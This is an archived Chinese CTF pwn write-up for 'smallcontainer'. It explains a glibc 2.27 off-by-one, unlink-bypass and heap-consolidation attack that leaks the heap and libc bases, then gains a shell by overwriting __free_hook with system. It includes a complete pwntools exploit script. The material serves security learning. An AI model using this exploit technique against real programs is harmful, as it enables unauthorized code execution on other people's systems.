---
title: PWN学习笔记vol.2 —— Off by one、Unlink和巅峰极客 2022的smallcontainer
author: Tover. L
blog_name: Tover's Blog
blog_url: https://tover.xyz/
source_url: https://tover.xyz/p/PWN-Note-2-Off-by-One-and-Unlink
published_at: '2025-02-17'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- writeup
- PWN
summary: 如题，这次是unsortedbin的利用
license: 版权归原作者所有
content_hash: sha256:1c9889efc92d6ced7f51b46a05d26966f0917a450f4b16ba321a05a20b06be84
---

> **原文标题**：PWN学习笔记vol.2 —— Off by one、Unlink和巅峰极客 2022的smallcontainer
> **作者 / 博客**：Tover. L（[Tover's Blog](https://tover.xyz/)）
> **原文链接**：<https://tover.xyz/p/PWN-Note-2-Off-by-One-and-Unlink>
> **发布日期**：2025-02-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

如题，这次写一下`unsortedbin`的利用，`unsortedbin`的检查比`tcachebin`和`fastbin`复杂很多，所以一直是（我的）一个很头痛的问题

题目：<https://www.nssctf.cn/problem/2513>

调试的`libc`：<https://ftp.gnu.org/gnu/libc/glibc-2.27.tar.gz>

# 漏洞点

这题的漏洞在`deit`函数的`check`中

![](./images/01.webp)

在`check`时如果遇到`0x11`就会改成`0x00`，妥妥的后门了

如果熟悉堆结构的话，会知道`0x11`是一个常出现在堆块的`size`中的数

看一下题目允许的堆块大小

![](./images/02.webp)

也就是如果分配`0x111`、`0x211`或`0x311`的堆块的话通过填满物理地址的上一个堆块，就可以把这个堆块的大小改成`0x100`、`0x200`或`0x300`

这里如果是把堆块大小改大的话，那么很简单地可以想到可以把物理地址的下一个堆块放到`tcachebin`中，然后改`fd`指针实现任意写

但这里只能改一字节，而且只能把字节改成`0x00`，也就是只能把下一个堆块的大小改小

PS：这种只溢出一字节的，在PWN中叫做[Off by one](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/off-by-one/)，`Off by one`不一定只能溢出`0x00`，只是这题做了限制而已

回想一下，在[笔记vol.1](https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext/#%E6%96%B9%E6%B3%95-1-%E6%9E%84%E9%80%A0%E5%81%87%E7%9A%84chunk)构造`fake_chunk`，如果乱构造的话会触发`malloc.c:4280`的条件（源码是[这个](https://ftp.gnu.org/gnu/libc/glibc-2.27.tar.gz)）

![](./images/03.webp)

当时并没说这个条件具体是做什么的

其实`prev_inuse`拿的就是`next_chunk`的`size`的最低为，假设`next_chunk`的`size`是`0x211`的话，那么`prev_inuse(next_chunk)`就是`1`，如果触发`Off by one`把大小改成`0x200`的话，`prev_inuse(next_chunk)`就是`0`

也就是除了把物理地址的下一个堆块改小外，这个漏洞还可以把当前堆块标记为未被使用的状态，也就是被`free`掉的状态

这里直接说结论，如果一个堆块被标记为`NOT INUSE`的话，那么在`free`掉这个堆块的物理相邻的堆块，而且被`free`的堆块不满足`tcachebin`或`fastbin`的条件时，就会尝试把这个`NOT INUSE`的堆块从它所在的`bin`中进行`unlink`操作，然后将被`free`的堆块和这个`NOT INUSE`的堆块进行合并（注意是物理地址的合并，不是`bin`的合并）

这里听着挺拗口的，可以在后面在慢慢体会这个过程

# 攻击思路

所以现在就有了一个可以修改`nextchunk`的`PREV_INUSE`位把堆块改成`NOT INUSE`的功能

然后我的想法是，可以在堆上叠出这样的一个东西

```
chunk1   <= PREV_INUSE=1
chunk2   <= PREV_INUSE=1
```

然后写满`chunk1`进行`Off by one`，就会把`chunk1`改成`NOT INUSE`

```
chunk1   <= PREV_INUSE=1
chunk2   <= PREV_INUSE=0
```

这时如果`delete`掉`chunk2`的话，就会触发堆块合并，把`chunk1`和`chunk2`合并，然后再`add`一个`chunk1`加`chunk2`大小的堆块，就可以得到一个新的堆块`chunk3`，其中`chunk3`的物理位置是原来`chunk1`加`chunk2`的位置

```
chunk3   <= PREV_INUSE=1 => chunk1
         <= PREV_INUSE=0 => chunk2
```

而且很重要的一点是，`chunk1`和`chunk3`指向同一个物理位置，注意这个过程中，`chunk1`都没有被`delete`过，所以这里`delete`掉`chunk3`后，就可以用`chunk1`的指针进行`uaf`

最后用[笔记vol.0](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)的打法，写`free_hook`即可

下面细说具体的操作

# Part.1 泄露heap_base

这题依然可以利用`tcachebin`泄露`heap_base`

首先`add`两个大小一样的堆块，然后依次`delete`掉，那么在对应的`tcachebin`上就会形成

```
chunk2 -> chunk1 -> NULL
```

这时`chunk2`的`fd`指针就会指向`chunk1`

然后再`add`一个一样大小的堆块，根据`tcache`的机制就可以拿到`chunk2`，而且这时`chunk2`的`fd`指针不会被清零，所以进行依次`show`就可以拿到`chunk1`的地址，也就泄露出`heap_base`

# Part.2 泄露libc_base

## 失败的方法

泄露`libc_base`的话我有想过用类似的方法，就是先把一个堆块`delete`到`unsortedbin`，这样就可以把`main_arena`的地址写到这个堆块的`fd`指针上，然后通过`add`把这个堆块拿回来，再用`show`去读`fd`指针

但实际操作下来好像不太行，首先因为题目对`add`的大小有限制，所以要到`unsortedbin`的话就要先把`tcachebin`填满，而且`add`的时候也要先把`tcachebin`的堆块全拿出来才能拿到那个在`unsortedbin`的堆块

然后在`malloc`的时候还有一段这个东西

![](./images/04.webp)

就是如果`malloc`时是从`unsortedbin`中拿堆块的话，就会有一个把`unsortedbin`的堆块放到合适的`bin`中的过程

其中有一个步骤是，先把这个堆块从`unsortedbin`上`unlink`出来（`malloc.c:3778`），然后再看这个拿出来的堆块`victim`是不是满足`tcachebin`的条件（`malloc.c:3791`），如果是的话就执行`tcache_put`把`victim`放到`tcachebin`中

注意这时如果我要拿到`unsortedbin`的话，就要先清空`tcachebin`，所以`tcache->counts[tc_idx] = 0`，也就会满足`malloc.c:3792`的条件

在`tcache_put`中会有一句`e->next = tcache->entries[tc_idx]`

![](./images/05.webp)

这里的`next`指针相当于在`unsortedbin`机制中的`fd`指针，也就是这一步会把在`unsortedbin`中拿出来的堆块的`fd`指针改为`0`

而题目中的`show`限制了只能拿到堆块的`fd`指针

![](./images/06.webp)

所以就搞不定了

## 通过堆块合并泄露

在攻击思路中有提到，通过`Off by one`可以触发堆块的合并，然后可以构造出两个指针指向同一个堆块，这样的话，如果用其中一个指针把堆块`delete`到`unsortedbin`中，就可以用另一个指针泄露出`main_arena`地址了

下面实际操作一波

如果要利用`Off by one`的话，就需要被`Off by one`的堆块的大小的低字节为`0x11`，这里首先排除`0x111`，因为这样在`Off by one`后需要把`0x100`的堆块放到`unsortedbin`中，这就需要`0x100`的`tcachebin`被填满，而题目`add`限制了不能分配`0x100`的堆块，所以就不太好操作

PS：感觉利用`Off by one`修改堆块大小后再`delete`也可以，不过这样就太麻烦了

然后因为合并后的堆块要小于`0x400`才能被`add`，所以分配的堆块越小越好，于是这里就选择使用`0x211`的堆块

再然后，被合并的堆块的大小要小于`0x400 - 0x210 = 0x1f0`，这里我就随便选一个`0x111`好了，也就是`add(0x108)`

注意在`add`的时候，十六进制的最低位要是`8`，这样才能在写满堆块后，堆块中的内容和下一个堆块的`size`相连

根据攻击思路的话，我现在需要先在堆上叠一个这样的东西

```
chunk0
chunk1(0x111)  <= aad(0x108)
chunk2(0x211)
not top_chunk
```

注意`chunk2`下面不能是`top_chunk`，不然一会`delete`的时候会把`chunk2`和`top_chunk`合并，而不是放到`unsortedbin`中

然后把`chunk1`写满触发`Off by one`，把`chunk2`的`size`改为`0x200`

```
chunk0
chunk1(0x111)  <= aad(0x108)
chunk2(0x200)
old_chunk2     <= 0x10 space
not top_chunk
```

最后对`chunk2`进行`delete`，因为我想把合并后的堆块放到`unsortedbin`中，所以在`delete`前还要先把大小为`0x200`的`unsortedbin`填满

## 绕过free的检查和报错

理论上这就会触发`chunk1`和`chunk2`的合并，但事情并没有这么简单

主要就是`free`的时候如果不是`tcachebin`或`fastbin`的堆块的话，就会对物理地址的上下两个堆块的`INUSE`状态进行检查，而且调用`unlink`的时候如果没构造好的话也会报错，下面细说

### 绕过double free

因为这时的`chunk2`并不是一个正常的堆块，所以在`delete`时需要绕过`free`中的一堆检查，不然程序会崩溃

首先第一个是老朋友`malloc.c:4280`

![](./images/03.webp)

就是`chunk2`的物理地址的下一个堆块的`PREV_INUSE`位要是`1`，不然就会被认为是对一个`NOT INUSE`的堆块进行`free`，触发`double free`错误

`nextchunk`就是上面我叠出来的`old_chunk2`，只需要把这个地方改成一个假的堆块头（`fake_chunk`）就可以绕过检查

这里我想把堆叠的正常一点，所以我会选择在`fake_chunk`下面加个正常的堆块`chunk3`，然后让`fake_chunk`的下一个堆块和`chunk3`的下一个堆块指向相同的堆块

大概就是

```
chunk0
chunk1(0x111)        <= aad(0x108)
chunk2(0x200)
fake_chunk(0x221)    <= 0x10 space
chunk3(0x211)
top_chunk
```

### 绕过prev_size

然后下一个要绕的地方是`malloc.c:4292`的`prevsize`

![](./images/07.webp)

这个地方大概说的是，如果当前堆块`PREV_INUSE`位为`0`的话（我现在`delete`的`chunk2`就是），就会把物理地址的上一个堆块从`bin`中给`unlink`出来，然后再和当前堆块进行合并

而要做这一步，首先需要找到物理地址的上一个堆块，这里的做法是通过当前堆块的地址减去当前堆块的`prev_size`

`chunk2`的`prev_size`就是`chunk1`的最后`8`个字节，如果我的`chunk1`是乱搞的话（比如写满字符`0`），就是

![](./images/08.webp)

这样在根据`prev_size`去找上一个堆块是就会找到一个不存在的地址，触发`SIGSEGV`

所以在写`chunk1`的时候，要在最后`8`字节写上`chunk1`的大小，这样`chunk_at_offset(p, -((long) prevsize))`拿到的就是`chunk1`，是一个正常的堆块

![](./images/09.webp)

注意这里`prev_size`写`0x110`

### 绕过unlink

如无意外到`malloc.c:4295`的`unlink`也会报`SIGSEGV`

这里的`unlink`是一个宏定义，所以调试追不进去

不妨先看看定义

![](./images/10.webp)

这里最起码`P->fd`和`P->bk`是一个可以访问的地址，我两个都是乱写的`0x3131313131313131`那就肯定报错了

问题是，这两个地址应该写什么呢

先看看`unlink`做了什么，除去一堆检查的话，主要就是一个简单的把`P`从双链表上拿下来的过程

```c
FD = P->fd
BK = P->bk
FD->bk = BK
BK->fd = FD
```

PS：[CTF Wiki](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/unlink/)上也有`unlink`的内容，可以先看看，虽然个人感觉也讲得不太清晰就是了。。。

这里我并不是想要利用`unlink`实现某些攻击，只是想绕过不让它报错而已

现在我能控制的是`P->fd`和`P->bk`，所以可以想到的一个简单的方法是，设

```
P->fd = P
P->bk = P
```

那么就是

```
FD = P->fd => FD = P
BK = P->bk => BK = P
```

然后

```
FD->bk = BK => FD->bk = P
BK->fd = FD => BK->fd = P
```

最终的结果依然还是

```
P->fd = P
P->bk = P
```

也就是在什么都没改变的情况下就顺利跑完了`unlink`

这时的`prev_chunk`长这样子

![](./images/11.webp)

### 绕过nextchunk的unlink

除了对上一个堆块进行合并的`unlink`外，在`malloc.c:4304`还有一处对下一个堆块合并的`unlink`

![](./images/12.webp)

这里的`nextchunk`即上面叠出来的`fake_chunk`，首先根据题目的条件，这里只有`0x10`的空间可以控制，不能写到这个`fake_chunk`的`fd`和`bk`，也就不能用`chunk2`的方法进行绕过

然后`fake_chunk`也不可能为`top_chunk`，所以`malloc.c:4298`的`if`是肯定要进的

最后就只剩绕过`malloc.c:4303`的条件了，就是检查`netchunk`是否`INUSE`

检查的方法是用`nextchunk`的地址加上`nextsize`找到`nextnextchunk`（源码中没有这个变量，名字我瞎编的），然后检查`nextnextchunk`的`PREV_INUSE`位

这里如果是按我现在的方式叠的话，`nextnextchunk`就是`top_chunk`，而`top_chunk`的`PREV_INUSE`位固定为`1`，所以就不会进这个`if`条件

PS：如果不想像我这样叠的话，也可以在`chunk3`中写下另一个假的堆头，然后把`nextnextchunk`指向这个堆头

## 泄露libc_base

如无意外上面绕完后就可以成功`delete`掉`chunk2`，并且触发`chunk1`和`chunk2`的合并（令合并后的堆块为`chunk4`好了），这时堆上大概长

```
chunk0
chunk4(0x311)        <= chunk1 point at here
fake_chunk(0x220)    <= contain chunk3
top_chunk
```

![](./images/13.webp)

注意这时`chunk4`已经被`delete`到`unsortedbin`上，所以`chunk4`的`fd`和`bk`都指向`main_arena`

虽然我不能直接拿到`chunk4`的指针，但是`chunk4`原来也是`chunk1`的位置，而且`chunk1`没被`delete`过，所以对`chunk1`进行`show`就可以拿到`chunk4`的`fd`，泄露出`libc_base`

# Part.3 写free_hook

触发堆块合并后，后面的事情就简单很多了

注意`0x311`其实是一个`tcachebin`的大小，只是因为合并前`0x200`的`tcachebin`被填满了，所以`chunk4`才会到`unsortedbin`中

这时需要先把`chunk4`挪到`tcachebin`中，只需要进行一次`add(0x308)`然后再`delete`掉就好，这时`tcachebin`上就是

```
chunk4 -> NULL
```

然后利用`chunk1`的指针，可以把`chunk4`的`fd`改成`free_hook`，这样`tcachebin`就是

```
chunk4 -> free_hook
```

进行两次`add(0x308)`后就可以把堆块分配到`free_hook`

最后在`free_hook`上写上`one_gadget`或者`system`然后`delete`就搞定了

# 参考Exp

```python
from pwn import *
from time import sleep
context.log_level = 'debug'
context.terminal = ['wt.exe', 'bash', '-c']
T = 0.1

LOCAL = False
AUTOGDB = True
if LOCAL:
    env = {'LD_LIBRARY_PATH': '.'}
    r = process('./service', env=env)
    if AUTOGDB:
        gid, g = gdb.attach(r, api=True, gdbscript='')
        sleep(1)
        AUTOGDB and g.execute('dir /path/to/glibc-2.27/malloc/') and sleep(T)
        AUTOGDB and g.execute('c') and sleep(T)
    else:
        gdb.attach(r, gdbscript='dir /path/to/glibc-2.27/malloc/')
        input('Waiting GDB...')
else:
    AUTOGDB = False
    r = remote('node4.anna.nssctf.cn', 28727)

def add(size):
    r.sendlineafter(b'> ', b'1')
    r.sendlineafter(b'size: ', str(size).encode())
    sleep(T)

def delete(index):
    r.sendlineafter(b'> ', b'2')
    r.sendlineafter(b'index: ', str(index).encode())
    sleep(T)

def edit(index, content):
    r.sendlineafter(b'> ', b'3')
    r.sendlineafter(b'index: ', str(index).encode())
    sleep(T)
    r.send(content)
    sleep(T)

def show(index):
    r.sendlineafter(b'> ', b'4')
    r.sendlineafter(b'index: ', str(index).encode())
    return bytes.fromhex(r.recvuntil(b'This', drop=True).decode())

AUTOGDB and g.execute('p "leak heap_base"') and sleep(T)
add(0x1f8)  # 0
add(0x1f8)  # 1
delete(0)
delete(1)
add(0x1f8)  # 0
AUTOGDB and g.execute('hexdump *(size_t*)$rebase(0x4100)-0x10 0x4096') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
heap_base = u64(show(0)[::-1].ljust(8, b'\x00')) - 0x260
print(f'{hex(heap_base) = }')
delete(0)

# make chunk_8(0x200) in unsortedbin
for _ in range(7):
    add(0x1f8)  # 0 - 6

for i in range(7):
    delete(i)

add(0x108)  # 0
add(0x208)  # 1
add(0x208)  # 2, split top_chunk
edit(0, b'0' * 0x108)
chunk0 = heap_base + 0x1050
# fd, bk = chunk0
# nextchunk->prev_size = 0x110
edit(0, p64(chunk0) + p64(chunk0) + b'0' * 0x0f0 + p64(0x110))  # or 0x11 -> 0x00

AUTOGDB and g.execute('p "unlink and leak libc_base"') and sleep(T)
AUTOGDB and g.execute('x/16gx $rebase(0x4100)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
#AUTOGDB and g.execute('b malloc.c:4291') and sleep(T)
edit(1, b'1' * 0x1f0 + p64(0x220) + p64(0x221))     # fake_chunk
delete(1)
AUTOGDB and g.execute('x/16gx $rebase(0x4100)') and sleep(T)
AUTOGDB and g.execute('bins') and sleep(T)
AUTOGDB and g.execute('hexdump *(size_t*)$rebase(0x4100)-0x10 0x450') and sleep(T)

#libc_base = u64(show(0)[::-1].ljust(8, b'\x00')) - 0x39fc80     # debug
libc_base = u64(show(0)[::-1].ljust(8, b'\x00')) - 0x3ebca0
print(f'{hex(libc_base) = }')

AUTOGDB and g.execute('p "uaf"') and sleep(T)
#libc = ELF('libc-2.27-debug.so')   # debug
# https://libc.blukat.me/d/libc6_2.27-3ubuntu1.5_amd64.so
libc = ELF('libc6_2.27-3ubuntu1.5_amd64.so')
libc_free_hook = libc_base + libc.symbols['__free_hook']
libc_system = libc_base + libc.symbols['system']
add(0x308)  # 1
delete(1)
edit(0, p64(libc_free_hook))
AUTOGDB and g.execute('bins') and sleep(T)

add(0x308)  # 1
add(0x308)  # 3
AUTOGDB and g.execute('x/16gx $rebase(0x4100)') and sleep(T)

edit(1, b'/bin/sh\x00')
edit(3, p64(libc_system))
delete(1)

r.interactive()
r.close()
```

# 历史笔记

- [PWN学习笔记vol.0 —— 复健与HNCTF 2022 WEEK4的ez_uaf](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/)
- [PWN学习笔记vol.1 —— Tcache、setcontext和CISCN 2021初赛的silverwolf](https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext/)
